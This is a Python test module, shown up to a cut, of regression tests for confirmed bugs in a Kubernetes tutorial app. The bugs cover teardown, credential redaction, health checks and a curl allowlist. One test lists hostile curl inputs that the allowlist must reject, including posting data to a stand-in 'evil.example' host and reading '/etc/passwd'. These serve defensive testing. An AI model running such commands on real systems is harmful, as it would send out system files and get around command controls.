# Copyright 2026 The Agent Substrate Authors
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.


"""Regression / proof tests for confirmed bugs filed in Issues #1–#27.

Every test in this module asserts the fixed behavior and is marked
``@pytest.mark.xfail(strict=True, ...)`` pointing to its GitHub issue.
While the bug is present, pytest records XFAIL and CI stays green; as soon as
an issue is fixed, ``strict=True`` turns the test into an XPASS failure so the
``@_bug(...)`` decorator can be removed and the test promoted to a permanent
regression guard.

Issues #16, #17 (browser SPA races) and #26 (docs/walk.py/test-invariant gaps)
are tracked without backend unit tests here.

Run standalone:
    .venv/bin/python -m pytest tests/test_review_bugs.py -rx
"""

from __future__ import annotations

import asyncio
import contextlib
import datetime
import http.server
import itertools
import json
import os
import shutil
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient

from tutor import ai, checks, cluster, config, environment, evidence, health, lessons, localapp, modelaccess, progress, runner, workspace
from tutor.ai import Message, TutorError
from tutor.ai.gemini import GeminiProvider
from tutor.ai.openai_compat import OpenAICompatibleProvider
from tutor.ai import prompts
from tutor.app import create_app
from tutor.setup import SetupRun, gke, kind

NOW = 1_800_000_000.0
_ISSUES_URL = "https://github.com/ragoler/substrate-tutorial/issues"


def _bug(issue: int, summary: str):
    """Mark a proof test as strict xfail linked to its GitHub issue."""
    return pytest.mark.xfail(strict=True, reason=f"{_ISSUES_URL}/{issue} — {summary}")


def _ago(seconds: float) -> str:
    return datetime.datetime.fromtimestamp(NOW - seconds, datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


@contextlib.contextmanager
def _make_client(monkeypatch: pytest.MonkeyPatch, tmp_path: Path):
    monkeypatch.setattr(config, "TUTOR_KEY_FILE", config.STATE_DIR / "tutor-api-key")
    monkeypatch.setattr(config, "SUBSTRATE_DIR", config.STATE_DIR / "substrate")
    monkeypatch.delenv("TUTOR_API_KEY", raising=False)
    monkeypatch.delenv("VERTEX_ACCESS_TOKEN", raising=False)
    health.forget()
    app = create_app("launch-token", {"testserver"})
    with TestClient(app, base_url="http://testserver") as client:
        session = client.post("/api/session", json={"token": "launch-token"}).json()["session"]
        client.headers["X-Tutor-Session"] = session
        yield client


def _k8s_node(name: str = "node-1", ready: bool = True) -> dict:
    return {
        "kind": "Node",
        "metadata": {"name": name, "creationTimestamp": _ago(86400)},
        "status": {"conditions": [{"type": "Ready", "status": "True" if ready else "False", "lastTransitionTime": _ago(600)}]},
    }


def _k8s_pod(
    name: str,
    namespace: str = "ate-system",
    ready: bool = True,
    phase: str = "Running",
    age_sec: float = 86400,
    unready_sec: float = 600,
    owner_kind: str = "ReplicaSet",
    controller: bool = True,
    container_statuses: list[dict] | None = None,
) -> dict:
    return {
        "kind": "Pod",
        "metadata": {
            "name": name,
            "namespace": namespace,
            "creationTimestamp": _ago(age_sec),
            "ownerReferences": [{"kind": owner_kind, "name": "owner-1", "controller": controller}] if owner_kind else [],
        },
        "status": {
            "phase": phase,
            "conditions": [{"type": "Ready", "status": "True" if ready else "False", "lastTransitionTime": _ago(unready_sec)}],
            "containerStatuses": container_statuses or [],
        },
    }


def _completed(rc: int = 0, stdout: str = "", stderr: str = "") -> subprocess.CompletedProcess:
    return subprocess.CompletedProcess(args=["cmd"], returncode=rc, stdout=stdout, stderr=stderr)


# =============================================================================
# P0 — Critical Security, Destructive Cluster/Data Loss & Core Invariants
# =============================================================================


@_bug(1, "GKE teardown unconditionally deletes shared regional Artifact Registry repo")
def test_p0_01_gke_teardown_must_not_delete_shared_regional_repository():
    """Issue P0-1: GKE teardown deletes shared regional Artifact Registry repo `substrate-tutorial`."""
    setup_a = gke.steps("my-project-123", "us-west1-c", "cluster-a")
    setup_b = gke.steps("my-project-123", "us-west1-b", "cluster-b")
    repo_a = next(s.env["ARTIFACT_REGISTRY_REPOSITORY"] for s in setup_a if "ARTIFACT_REGISTRY_REPOSITORY" in s.env)
    repo_b = next(s.env["ARTIFACT_REGISTRY_REPOSITORY"] for s in setup_b if "ARTIFACT_REGISTRY_REPOSITORY" in s.env)
    teardown_b = gke.teardown_steps("my-project-123", "us-west1-b", "cluster-b")
    cleanup_argv = next(s.argv for s in teardown_b if s.argv and "cleanup-gcp" in s.argv[0])

    # Either each cluster uses its own cluster-scoped repository OR teardown must not delete a shared repo.
    assert repo_a != repo_b or "--delete-repository" not in cleanup_argv


@_bug(2, "Failed existing setup overwrites kubeconfig before updating settings.cluster")
def test_p0_02_failed_existing_setup_must_not_expose_existing_cluster_to_health_fix(monkeypatch):
    """Issue P0-2: Failed `existing` setup overwrites kubeconfig while keeping settings.cluster=='gke'."""
    config.Settings(
        cluster="gke",
        gke_project="my-project-123",
        gke_location="us-west1-c",
        gke_cluster="old-tutorial-cluster",
    ).save()
    config.STATE_DIR.mkdir(parents=True, exist_ok=True)
    config.KUBECONFIG.write_text("original-gke-kubeconfig")

    # Skip git clone & go build so only copy_context + verify_step execute.
    (config.STATE_DIR / "substrate").mkdir(parents=True, exist_ok=True)
    (config.STATE_DIR / "substrate" / "go.mod").write_text("module example\n")
    monkeypatch.setattr(config, "SUBSTRATE_DIR", config.STATE_DIR / "substrate")
    monkeypatch.setattr(gke, "build_cli_step", lambda: gke.Step("Build", action=lambda: "ok"))

    def fake_subproc(argv, *args, **kwargs):
        if argv[:3] == ["kubectl", "config", "view"]:
            return _completed(0, "apiVersion: v1\nclusters:\n- name: prod-brought-cluster\n")
        if argv[:3] == ["kubectl", "ate", "get"]:
            return _completed(1, "", "Substrate not ready on prod-brought-cluster")
        return _completed(0, "")

    monkeypatch.setattr(subprocess, "run", fake_subproc)
    monkeypatch.setattr(gke.subprocess, "run", fake_subproc)

    steps = gke.existing_steps("prod-brought-cluster", "us-docker.pkg.dev/my-project-123/repo", "linux/amd64")

    async def _run():
        run = SetupRun("setup", steps)
        run.start()
        return [ev async for ev in run.stream()]

    events = asyncio.run(_run())
    assert events[-1]["ok"] is False

    # After a failed `existing` setup, kubeconfig must NOT point at prod-brought-cluster while
    # settings.cluster still grants health.fix() mutation rights ("gke"/"kind").
    kube_text = config.KUBECONFIG.read_text() if config.KUBECONFIG.exists() else ""
    if "prod-brought-cluster" in kube_text:
        assert config.Settings.load().cluster not in ("gke", "kind")


@_bug(3, "kind.steps() deploys ate-system before switching kubectl context")
def test_p0_03_kind_setup_switches_context_before_deploying_substrate():
    """Issue P0-3: kind.steps() deploys ATE_INSTALL_KIND=true BEFORE switching kubectl context."""
    steps = kind.steps()
    use_ctx_idx = next(i for i, s in enumerate(steps) if s.argv[:3] == ["kubectl", "config", "use-context"])
    deploy_idx = next(i for i, s in enumerate(steps) if "ate-setup" in " ".join(s.argv))
    assert use_ctx_idx < deploy_idx


@_bug(4, "curl allowlist bypassed via empty --<opt>= syntax")
@pytest.mark.parametrize(
    "cmd",
    [
        "curl --data= https://evil.example localhost:8000",
        "curl --data= file:///etc/passwd localhost:8000",
        "curl --header= --output=/tmp/pwned localhost:8000",
        "curl --data= --data=@/etc/passwd localhost:8000",
    ],
)
def test_p0_04_curl_empty_attached_option_cannot_bypass_allowlist(cmd):
    """Issue P0-4: Empty `--opt=` syntax bypasses curl URL/flag/@file allowlist."""
    with pytest.raises(runner.CommandError):
        runner.parse(cmd)


@_bug(5, "/api/tutor/ask and /explain leak credentials in prompt and tutor-memory.json")
def test_p0_05a_tutor_ask_and_explain_redact_credentials_in_prompt_and_memory(monkeypatch, tmp_path):
    """Issue P0-5a: /api/tutor/ask and /api/tutor/explain send & store raw credentials unredacted."""
    secret = "super-secret-api-key-999999"
    config.save_gemini_api_key(secret)
    seen_payloads: list[str] = []

    class RecordingProvider:
        async def generate(self, system: str, messages: list[Message]) -> str:
            seen_payloads.append(system + "\n" + "\n".join(m.text for m in messages))
            return "Try checking your code."

    monkeypatch.setattr(ai, "provider_for", lambda settings: RecordingProvider())
    with _make_client(monkeypatch, tmp_path) as client:
        r1 = client.post(
            "/api/tutor/ask",
            json={"step": "your-first-actor/02-write-the-agent", "question": f"Why did {secret} fail?"},
        )
        assert r1.status_code == 200
        r2 = client.post(
            "/api/tutor/explain",
            json={"step": "your-first-actor/02-write-the-agent", "command": f"curl -H {secret} localhost:8000", "message": "refused"},
        )
        assert r2.status_code == 200
        r3 = client.post(
            "/api/tutor/ask",
            json={"step": "your-first-actor/02-write-the-agent", "question": "Follow up"},
        )
        assert r3.status_code == 200

    memory_text = (config.STATE_DIR / "tutor-memory.json").read_text()
    assert all(secret not in payload for payload in seen_payloads)
    assert secret not in memory_text


@_bug(5, "FrontDoor and LocalAgent leak credential env vars to learner subprocesses")
def test_p0_05b_frontdoor_and_localagent_strip_all_credential_env_vars(monkeypatch):
    """Issue P0-5b: FrontDoor leaks all 4 credential env vars; LocalAgent leaks TUTOR_API_KEY."""
    secrets_map = {
        "GEMINI_API_KEY": "gem-secret-11111111",
        "GOOGLE_API_KEY": "goog-secret-22222222",
        "VERTEX_ACCESS_TOKEN": "vtx-secret-33333333",
        "TUTOR_API_KEY": "tut-secret-44444444",
    }
    for k, v in secrets_map.items():
        monkeypatch.setenv(k, v)

    workspace.write(
        "agent.py",
        "import os, sys\n"
        "leaked = [k for k in ('GEMINI_API_KEY','GOOGLE_API_KEY','VERTEX_ACCESS_TOKEN','TUTOR_API_KEY') if k in os.environ]\n"
        "print('LEAKED:' + ','.join(leaked), flush=True)\n"
        "sys.exit(1)\n",
    )
    with pytest.raises(localapp.LocalAgentError) as agent_err:
        with localapp.LocalAgent():
            pass
    assert "LEAKED:\n" in str(agent_err.value) or str(agent_err.value).endswith("LEAKED:")

    workspace.write(
        "frontdoor.py",
        "import os, sys\n"
        "leaked = [k for k in ('GEMINI_API_KEY','GOOGLE_API_KEY','VERTEX_ACCESS_TOKEN','TUTOR_API_KEY') if k in os.environ]\n"
        "print('LEAKED:' + ','.join(leaked), flush=True)\n"
        "sys.exit(1)\n",
    )
    with pytest.raises(localapp.LocalAgentError) as door_err:
        with localapp.FrontDoor():
            pass
    assert "LEAKED:\n" in str(door_err.value) or str(door_err.value).endswith("LEAKED:")


@_bug(5, "Redaction misses shadowed env vars, rotated Vertex tokens, and split ANSI escapes")
def test_p0_05c_redaction_covers_shadowed_env_vars_rotated_vertex_tokens_and_split_ansi(monkeypatch):
    """Issue P0-5c: Shadowed env secrets, rotated Vertex tokens, and split ANSI chunks leak secrets."""
    monkeypatch.setattr(config, "TUTOR_KEY_FILE", config.STATE_DIR / "tutor-api-key")
    monkeypatch.setattr(modelaccess, "_last_token", "")
    file_key = "file-gemini-key-111111"
    env_gem = "env-gemini-key-222222"
    env_goog = "env-google-key-333333"
    env_vtx = "env-vertex-tok-444444"
    config.save_gemini_api_key(file_key)
    monkeypatch.setenv("GEMINI_API_KEY", env_gem)
    monkeypatch.setenv("GOOGLE_API_KEY", env_goog)
    monkeypatch.setenv("VERTEX_ACCESS_TOKEN", env_vtx)

    redacted = environment.redact(f"{file_key} {env_gem} {env_goog} {env_vtx}")
    for sec in (file_key, env_gem, env_goog, env_vtx):
        assert sec not in redacted

    # Rotated Vertex tokens: token 1 must still be redacted after token 2 is issued.
    tokens = iter(["fake-vertex-token-first-aaaa", "fake-vertex-token-second-bbbb"])

    class FakeCreds:
        token = ""

        def refresh(self, _req):
            self.token = next(tokens)

    import google.auth

    monkeypatch.setattr(modelaccess, "_credentials", None)
    monkeypatch.setattr(google.auth, "default", lambda scopes=None: (FakeCreds(), "my-project-123"))
    t1 = modelaccess.vertex_token()
    t2 = modelaccess.vertex_token()
    assert t1 not in environment.redact(f"old={t1} new={t2}")

    # Split ANSI escape inside secret across two StreamCleaner reads.
    cleaner = environment.StreamCleaner()
    out = cleaner.feed("key=file-gemini-\x1b[0") + cleaner.feed("mkey-111111\n") + cleaner.flush()
    assert file_key not in out and "file-gemini-" not in out


@_bug(5, "Provider TutorError exposes raw HTTP body containing API keys")
def test_p0_05d_provider_tutor_errors_redact_credentials(monkeypatch):
    """Issue P0-5d: OpenAICompatibleProvider leaks echoed API key verbatim in TutorError."""
    monkeypatch.setattr(config, "TUTOR_KEY_FILE", config.STATE_DIR / "tutor-api-key")
    secret = "fake-tutor-secret-987654321"
    config.save_tutor_api_key(secret)

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            body = json.dumps({"error": f"Incorrect API key provided: {secret}"}).encode()
            self.send_response(401)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        provider = OpenAICompatibleProvider("m", f"http://127.0.0.1:{port}/v1", api_key=secret)
        with pytest.raises(TutorError) as exc:
            asyncio.run(provider.generate("sys", [Message("user", "hi")]))
        assert secret not in str(exc.value)
    finally:
        server.shutdown()
        server.server_close()


# =============================================================================
# P1 — Major Bugs, Linux/GKE Failures, State Races & False-Passing Checks
# =============================================================================


@_bug(6, "Linux reap_orphans() truncates ps command at COLUMNS and deletes background-jobs.json")
def test_p1_06_reap_orphans_works_with_narrow_columns_on_linux(monkeypatch):
    """Issue P1-6: Linux `ps -o command=` truncates to $COLUMNS, breaking reap_orphans()."""
    monkeypatch.setenv("COLUMNS", "40")
    proc = subprocess.Popen(
        [sys.executable, "-u", "-c", "import time; time.sleep(60)", "agent.py"],
        start_new_session=True,
    )
    try:
        dead = subprocess.Popen(["true"])
        dead.wait()
        config.STATE_DIR.mkdir(parents=True, exist_ok=True)
        (config.STATE_DIR / "background-jobs.json").write_text(
            json.dumps({"owner": dead.pid, "jobs": [{"pid": proc.pid, "marker": "agent.py"}]})
        )
        assert runner.reap_orphans() == 1
    finally:
        try:
            proc.kill()
            proc.wait(timeout=3)
        except OSError:
            pass


@_bug(7, "/api/run returns after 1.5s before slow GKE proxy binds its local port")
def test_p1_07_background_proxy_readiness_on_slow_gke_startup(monkeypatch, tmp_path):
    """Issue P1-7 (live GKE repro): /api/run returns after 1.5s before slow proxy binds its port."""
    # Emulates GKE `kubectl ate proxy actor` taking ~2.2s to bind its local port.
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]

    workspace.write(
        "agent.py",
        "import socket, time\n"
        "time.sleep(2.2)\n"
        f"s = socket.create_server(('127.0.0.1', {port}))\n"
        f"print('Proxying 127.0.0.1:{port} -> tutorial/alice:80', flush=True)\n"
        "time.sleep(30)\n",
    )
    config.Settings(agent_port=port).save()
    with _make_client(monkeypatch, tmp_path) as client:
        try:
            with client.stream("POST", "/api/run", json={"command": "python3 agent.py"}) as resp:
                assert resp.status_code == 200
                events = [json.loads(line) for line in resp.iter_lines() if line.strip()]
            assert any(ev["type"] == "background" for ev in events)
            # Immediately connecting after /api/run returns should succeed once the runner waits for port readiness.
            with socket.create_connection(("127.0.0.1", port), timeout=0.2):
                pass
        finally:
            for job in client.get("/api/jobs").json()["jobs"]:
                client.delete(f"/api/jobs/{job['id']}")


@_bug(8, "gke._record_disks() only checks .endswith(f'_{cluster}'), matching wrong location/project")
def test_p1_08_record_disks_rejects_different_location_or_non_gke_context(monkeypatch):
    """Issue P1-8: _record_disks() matches `.endswith(f'_{cluster}')`, targeting wrong-location clusters."""
    fake_pvs = {
        "items": [
            {
                "spec": {
                    "csi": {
                        "driver": "pd.csi.storage.gke.io",
                        "volumeHandle": "projects/my-project-123/zones/us-east1-b/disks/pvc-live-prod",
                    }
                }
            }
        ]
    }

    def fake_subproc(argv, *args, **kwargs):
        if "config" in argv:
            return _completed(0, "gke_my-project-123_us-east1-b_substrate-tutorial\n")
        return _completed(0, json.dumps(fake_pvs))

    monkeypatch.setattr(gke.subprocess, "run", fake_subproc)
    # Tearing down a cluster in us-west1-c must NOT record PVs from us-east1-b.
    msg = gke._record_disks("my-project-123", "substrate-tutorial")
    assert "no disks were noted" in msg or not gke._disks_file().exists()


@_bug(9, "GeminiProvider omits vertexai=False in api-key mode")
def test_p1_09a_gemini_provider_api_key_mode_overrides_vertex_env(monkeypatch):
    """Issue P1-9a: GeminiProvider omits vertexai=False, so GOOGLE_GENAI_USE_VERTEXAI=true hijacks api-key mode."""
    monkeypatch.setenv("GOOGLE_GENAI_USE_VERTEXAI", "true")
    monkeypatch.setenv("GOOGLE_CLOUD_PROJECT", "my-project-123")
    provider = GeminiProvider("gemini-3.5-flash-lite", api_key="test-aistudio-key")
    assert provider._client.vertexai is False


@_bug(9, "OpenAI-compatible tutor_model overwrites lesson GEMINI_MODEL")
def test_p1_09b_openai_compat_tutor_model_does_not_overwrite_lesson_gemini_model():
    """Issue P1-9b: Non-Gemini tutor_model (e.g. llama3.2 for Ollama) leaks into lesson GEMINI_MODEL."""
    settings = config.Settings(
        model_access="api-key",
        tutor_provider="openai-compatible",
        tutor_base_url="http://localhost:11434/v1",
        tutor_model="llama3.2",
    )
    variables = config.lesson_variables(settings)
    assert variables["GEMINI_MODEL"] == config.DEFAULT_GEMINI_MODEL


@_bug(10, "Ch 1-2 local checks omit DATA_DIR isolation and corrupt workspace/data/history.json")
def test_p1_10_ch1_ch2_local_checks_isolate_data_dir_and_do_not_corrupt_history(monkeypatch):
    """Issue P1-10: a_real_model & Ch 1 checks lack DATA_DIR isolation, corrupting history.json and failing on v5."""
    monkeypatch.setattr(cluster, "run", lambda *a, **kw: _completed(0, "sha256:abc\n"))
    monkeypatch.setattr(cluster, "local_image", lambda tag, reg: f"{reg}/chat-agent@sha256:v2digest" if tag == "v2" else f"{reg}/chat-agent@sha256:v1digest")
    monkeypatch.setattr(cluster, "pushed_image", lambda tag, reg: f"{reg}/chat-agent@sha256:v2digest" if tag == "v2" else f"{reg}/chat-agent@sha256:v1digest")
    course = lessons.load_course()
    ch, step = course.step("save-points-and-copies/01-know-your-name")
    v5_code = lessons.learner_file(ch, step.index, "agent.py", "solution", config.lesson_variables(config.Settings()))
    assert v5_code is not None
    workspace.write("agent.py", v5_code)

    data_dir = config.WORKSPACE_DIR / "data"
    data_dir.mkdir()
    history_file = data_dir / "history.json"
    original = [{"role": "user", "text": "learner-kept-message"}]
    history_file.write_text(json.dumps(original))

    # Running a_real_model twice must not corrupt workspace/data/history.json and must pass both times.
    r1 = checks.run("a_real_model", config.Settings())
    r2 = checks.run("a_real_model", config.Settings())
    assert r1.passed and r2.passed
    assert json.loads(history_file.read_text()) == original


@_bug(11, "leave_nothing_behind false-passes when forget() leaks deleted user's proxy")
def test_p1_11a_leave_nothing_behind_catches_leaked_proxy_in_forget():
    """Issue P1-11a: leave_nothing_behind false-passes when forget() leaks the deleted user's proxy."""
    course = lessons.load_course()
    ch, step = course.step("a-front-door/04-leave-nothing-behind")
    code = lessons.learner_file(ch, step.index, "frontdoor.py", "solution", config.lesson_variables(config.Settings()))
    assert code is not None
    broken = code.replace('if entry["proxy"]:\n            entry["proxy"].terminate()', "pass")
    assert broken != code
    workspace.write("frontdoor.py", broken)
    assert checks.run("leave_nothing_behind", config.Settings()).passed is False


@_bug(11, "leave_nothing_behind false-passes on NoneType.terminate() crash deleting unwoken user")
def test_p1_11b_leave_nothing_behind_catches_crash_deleting_unwoken_user():
    """Issue P1-11b: leave_nothing_behind false-passes when DELETE on an unwoken user crashes (None.terminate)."""
    course = lessons.load_course()
    ch, step = course.step("a-front-door/04-leave-nothing-behind")
    code = lessons.learner_file(ch, step.index, "frontdoor.py", "solution", config.lesson_variables(config.Settings()))
    assert code is not None
    broken = code.replace('if entry["proxy"]:\n            entry["proxy"].terminate()', 'entry["proxy"].terminate()')
    assert broken != code
    workspace.write("frontdoor.py", broken)
    assert checks.run("leave_nothing_behind", config.Settings()).passed is False


@_bug(12, "health.look() ate-system fallback false-passes or falsely claims Substrate missing")
def test_p1_12a_health_ate_system_query_failure_does_not_false_pass_or_claim_uninstalled(monkeypatch):
    """Issue P1-12a: Failed `kubectl get nodes,pods -n ate-system` false-passes (0 workers) or claims Substrate missing."""
    worker_pod = _k8s_pod("chat-agents-1", namespace=config.WORKER_NAMESPACE, ready=True)

    def _run_case(worker_items: list[dict]):
        def fake_run(argv, *args, **kwargs):
            cmd = " ".join(argv)
            if "get nodes,pods" in cmd:
                return _completed(1, "", "request timed out")
            if "get nodes" in cmd:
                return _completed(0, "NAME\nnode-1\n")
            if f"-n {config.WORKER_NAMESPACE}" in cmd:
                return _completed(0, json.dumps({"items": worker_items}))
            return _completed(0, "")

        monkeypatch.setattr(cluster, "run", fake_run)
        return health.look(config.Settings(cluster="gke"))

    # Case A: 0 workers -> must NOT report healthy ok=True when ate-system could not be read.
    h_empty = _run_case([])
    assert h_empty.ok is False

    # Case B: 1 worker -> must NOT claim Substrate was uninstalled/missing due to transient timeout.
    h_workers = _run_case([worker_pod])
    assert not any("missing from the cluster" in p.what for p in h_workers.problems)


@_bug(12, "Failed/Evicted pod in ate-system satisfies _ESSENTIAL component check")
def test_p1_12b_health_failed_or_job_pod_does_not_satisfy_essential_component():
    """Issue P1-12b: Evicted/Failed pod in ate-system satisfies _ESSENTIAL and hides missing ate-api-server."""
    items = [
        _k8s_node(),
        _k8s_pod("ate-api-server-dead", ready=False, phase="Failed"),
        _k8s_pod("atenet-router-ok", ready=True, phase="Running"),
    ]
    problems, _ = health.judge("gke", items, NOW)
    assert any("ate-api-server" in p.what for p in problems)


@_bug(12, "STARTING_SECONDS=300 masks CrashLoopBackOff pods for 5 minutes")
def test_p1_12c_health_reports_crashloopbackoff_pod_even_when_younger_than_300s():
    """Issue P1-12c (live GKE repro): STARTING_SECONDS=300 hides CrashLoopBackOff pods for 5 minutes."""
    crashing = _k8s_pod(
        "ate-controller-abc",
        ready=False,
        age_sec=180,
        unready_sec=180,
        container_statuses=[{"name": "controller", "ready": False, "state": {"waiting": {"reason": "CrashLoopBackOff"}}}],
    )
    items = [
        _k8s_node(),
        _k8s_pod("ate-api-server-1", ready=True),
        _k8s_pod("atenet-router-1", ready=True),
        crashing,
    ]
    problems, _ = health.judge("gke", items, NOW)
    assert any("ate-controller-abc" in p.detail for p in problems)


@_bug(13, "cluster.py crashes on Go JSON null slices, non-dict log lines, and invalid UTF-8")
def test_p1_13_cluster_handles_null_json_slices_nondict_logs_and_invalid_utf8(monkeypatch):
    """Issue P1-13: cluster.py crashes on Go JSON null slices, non-dict log lines, and non-UTF-8 bytes."""
    monkeypatch.setattr(cluster, "run", lambda *a, **kw: _completed(0, "null\n"))
    assert cluster.local_image("v1", "localhost:5001") is None

    monkeypatch.setattr(cluster, "run", lambda *a, **kw: _completed(0, '{"actors": null}\n'))
    assert cluster.list_actors() == []

    monkeypatch.setattr(cluster, "run", lambda *a, **kw: _completed(0, '{"workers": null}\n'))
    assert cluster.list_workers() == []

    assert cluster.actor_has_own_snapshot({"status": {"snapshots": None}}) is False

    monkeypatch.setattr(cluster, "run", lambda *a, **kw: _completed(0, "123\n"))
    assert isinstance(cluster.actor_logs("alice"), str)

    monkeypatch.undo()
    res = cluster.run([sys.executable, "-c", "import sys; sys.stdout.buffer.write(b'ok\\xff\\xfe')"])
    assert res.returncode == 0


@_bug(14, "Corrupt null entries in tutor-memory.json or progress.json crash startup/check")
def test_p1_14a_corrupt_tutor_memory_or_progress_does_not_crash_startup_or_check(monkeypatch):
    """Issue P1-14a: Null entries in tutor-memory.json or progress.json crash create_app() / record_check()."""
    config.STATE_DIR.mkdir(parents=True, exist_ok=True)
    (config.STATE_DIR / "tutor-memory.json").write_text(
        json.dumps({"conversations": {"your-first-actor/02-write-the-agent": None}})
    )
    app = create_app("tok", {"testserver"})
    assert app is not None

    config.PROGRESS_FILE.write_text(
        json.dumps({"version": 2, "steps": {"your-first-actor/02-write-the-agent": None}})
    )
    entry = progress.record_check("your-first-actor/02-write-the-agent", True)
    assert entry["passed"] is True


@_bug(14, "Setup final save() loads Settings before 60s worker_image(), losing concurrent edits")
def test_p1_14b_setup_save_does_not_clobber_concurrent_settings_update(monkeypatch):
    """Issue P1-14b: Setup's final save() loads Settings before 60s worker_image(), losing concurrent updates."""
    entered = threading.Event()
    release = threading.Event()

    def slow_worker_image():
        entered.set()
        release.wait(timeout=5)
        return "ghcr.io/agent-substrate/substrate/ateworker-gvisor:v1.0.1@sha256:deadbeef"

    monkeypatch.setattr(kind, "worker_image", slow_worker_image)
    save_action = kind.steps()[-1].action
    assert save_action is not None

    t = threading.Thread(target=save_action)
    t.start()
    assert entered.wait(timeout=5)
    s = config.Settings.load()
    s.agent_port = 9099
    s.save()
    release.set()
    t.join(timeout=5)

    assert config.Settings.load().agent_port == 9099


@_bug(14, "Concurrent modelaccess.vertex_token() refresh error raises AttributeError")
def test_p1_14c_vertex_token_concurrent_refresh_error_does_not_raise_attribute_error(monkeypatch):
    """Issue P1-14c: Concurrent vertex_token() refresh failure sets _credentials=None, crashing sibling thread."""
    import google.auth.exceptions

    barrier = threading.Barrier(2)
    calls = {"n": 0}
    lock = threading.Lock()

    class RacyCreds:
        token = "fake-vertex-token-ok-123456"

        def refresh(self, _req):
            with lock:
                calls["n"] += 1
                idx = calls["n"]
            barrier.wait(timeout=5)
            if idx == 1:
                raise google.auth.exceptions.RefreshError("transient")
            time.sleep(0.05)

    monkeypatch.setattr(modelaccess, "_credentials", RacyCreds())
    errors: list[Exception] = []

    def worker():
        try:
            modelaccess.vertex_token()
        except modelaccess.ModelAccessError:
            pass
        except Exception as exc:  # noqa: BLE001
            errors.append(exc)

    threads = [threading.Thread(target=worker), threading.Thread(target=worker)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=5)
    assert not errors, f"Unexpected non-ModelAccessError: {errors}"


@_bug(15, "start.sh requires Perl shasum, missing on minimal Linux")
def test_p1_15a_start_sh_works_without_shasum_on_linux():
    """Issue P1-15a: start.sh requires Perl `shasum`, which is missing on minimal Linux distributions."""
    script = (config.REPO_ROOT / "start.sh").read_text()
    # start.sh should not unconditionally call `shasum` without fallback/python hashlib.
    assert "shasum -a 256" not in script or "sha256sum" in script or "hashlib" in script


@_bug(15, "Relative TUTORIAL_STATE_DIR/TUTORIAL_WORKSPACE_DIR not resolved to absolute paths")
def test_p1_15b_relative_tutorial_state_dir_resolves_to_absolute_path(tmp_path):
    """Issue P1-15b: Relative TUTORIAL_STATE_DIR stays relative, crashing Path.as_uri() and breaking KUBECONFIG."""
    env = {**os.environ, "TUTORIAL_STATE_DIR": "rel_state", "TUTORIAL_WORKSPACE_DIR": "rel_ws"}
    out = subprocess.check_output(
        [sys.executable, "-c", "from tutor import config; print(config.STATE_DIR.is_absolute(), config.WORKSPACE_DIR.is_absolute())"],
        cwd=config.REPO_ROOT,
        env=env,
        text=True,
    ).strip()
    assert out == "True True"


@_bug(18, "evidence.py is hardcoded to Chapters 1-2 (alice/bob/carol, v1/v2)")
def test_p1_18_evidence_collects_ch3_to_ch5_templates_actors_tags_and_policies(monkeypatch):
    """Issue P1-18 (live GKE repro): evidence.py only collects Ch 1-2 actors/templates/carol policy."""
    monkeypatch.setattr(cluster, "ate", lambda *args, **kw: _completed(0, "ok\n"))
    monkeypatch.setattr(cluster, "kubectl", lambda *args, **kw: _completed(0, "ok\n"))
    monkeypatch.setattr(
        cluster,
        "get_template",
        lambda name: {"status": {"goldenSnapshotStatus": {"errorMessage": "probe failed"}}} if name == config.TEMPLATE_V3 else None,
    )
    monkeypatch.setattr(
        cluster,
        "list_actors",
        lambda: [{"metadata": {"name": "dave"}, "status": {"state": "ACTOR_STATE_RUNNING"}}],
    )
    monkeypatch.setattr(cluster, "actor_logs", lambda name: f"traceback from {name}" if name == "dave" else "")

    course = lessons.load_course()
    _, step = course.step("state-that-lasts/02-a-volume")
    views = evidence.collect(step)
    joined_keys = " ".join(views.keys())
    assert config.TEMPLATE_V3 in joined_keys
    assert "dave" in joined_keys


# =============================================================================
# P2 — Moderate Bugs (Caches, Checks, Allowlist, Leaks, APIs, GCP, Tests)
# =============================================================================


@_bug(19, "cluster._in_registry and health._latest caches survive teardown")
def test_p2_19_teardown_clears_in_registry_and_health_caches(monkeypatch, tmp_path):
    """Issue P2-19: cluster._in_registry and health._latest survive teardown, causing stale passes."""
    config.Settings(cluster="existing", registry="localhost:5001", platform="linux/amd64").save()
    cluster._in_registry.add("localhost:5001/chat-agent@sha256:deadbeef")
    try:
        with _make_client(monkeypatch, tmp_path) as client:
            health._latest = health.Health(problems=[health.Problem("broken", "detail")], checked=time.time())
            with client.stream("POST", "/api/setup/teardown") as resp:
                assert resp.status_code == 200
                _ = list(resp.iter_lines())

        assert "localhost:5001/chat-agent@sha256:deadbeef" not in cluster._in_registry
        assert health._latest is None
    finally:
        cluster._in_registry.discard("localhost:5001/chat-agent@sha256:deadbeef")
        health.forget()


@_bug(20, "egress_policy/inject_the_key false-pass on TimeoutError and empty replies")
def test_p2_20a_egress_policy_and_inject_the_key_reject_timeout_and_empty_reply(monkeypatch):
    """Issue P2-20a: egress_policy false-passes on TimeoutError; inject_the_key false-passes on empty reply."""
    from tutor.checks import a_real_model

    carol_running = {
        "metadata": {"name": "carol"},
        "status": {
            "state": "ACTOR_STATE_RUNNING",
            "templateName": config.TEMPLATE_V2,
            "snapshots": [{"owner": "SNAPSHOT_OWNER_ACTOR"}],
        },
    }
    monkeypatch.setattr(cluster, "get_actor", lambda name: carol_running if name == "carol" else None)
    monkeypatch.setattr(
        cluster,
        "get_egress_policy",
        lambda name: {
            "rules": [
                {
